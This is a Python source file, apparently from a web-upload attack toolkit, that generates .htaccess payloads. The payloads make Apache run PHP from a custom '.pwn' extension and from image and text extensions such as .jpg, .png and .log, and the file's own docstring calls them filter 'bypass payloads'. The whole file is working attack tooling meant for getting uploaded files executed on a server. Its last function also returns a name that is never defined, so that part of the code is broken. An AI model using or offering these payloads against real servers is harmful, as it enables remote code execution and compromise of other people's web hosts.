"""
.htaccess Payload Generator
Generates .htaccess configuration payloads for PHP execution
"""

import json
import os
from typing import List, Dict


class HtaccessGenerator:
    """Generate .htaccess bypass payloads"""
    
    def __init__(self, config_path: str = None):
        if config_path is None:
            config_path = os.path.join(
                os.path.dirname(os.path.dirname(os.path.dirname(__file__))),
                'config', 'payloads.json'
            )
        
        with open(config_path, 'r', encoding='utf-8') as f:
            self.config = json.load(f)
        
        self.htaccess = self.config.get('htaccess', {})
    
    def generate_addhandler(self, extension: str = "pwn") -> str:
        return f"AddHandler application/x-httpd-php .{extension}\nAddType application/x-httpd-php .{extension}"
    
    def generate_sethandler(self, extension: str = "pwn") -> str:
        return f'<FilesMatch "\\.{extension}$">\nSetHandler application/x-httpd-php\n</FilesMatch>'
    
    def generate_bypass_filtering(self, extensions: List[str] = None) -> str:
        if extensions is None:
            extensions = ['jpg', 'png', 'gif', 'txt', 'log']
        ext_str = ' '.join([f'.{ext}' for ext in extensions])
        return f"AddType application/x-httpd-php {ext_str}"
    
    def generate_all(self, custom_ext: str = "pwn") -> Dict[str, str]:
        return {
            'addhandler': self.generate_addhandler(custom_ext),
            'sethandler': self.generate_sethandler(custom_ext),
            'bypass_filtering': self.generate_bypass_filtering()
        }


if __name__ == "__main__":
    generator = HtaccessGenerator()
    payloads = generator.generate_all()
    for technique, content in payloads.items():
        print(f"{technique}: {content}")


def get_htaccess_payloads():
    return htaccess_payloads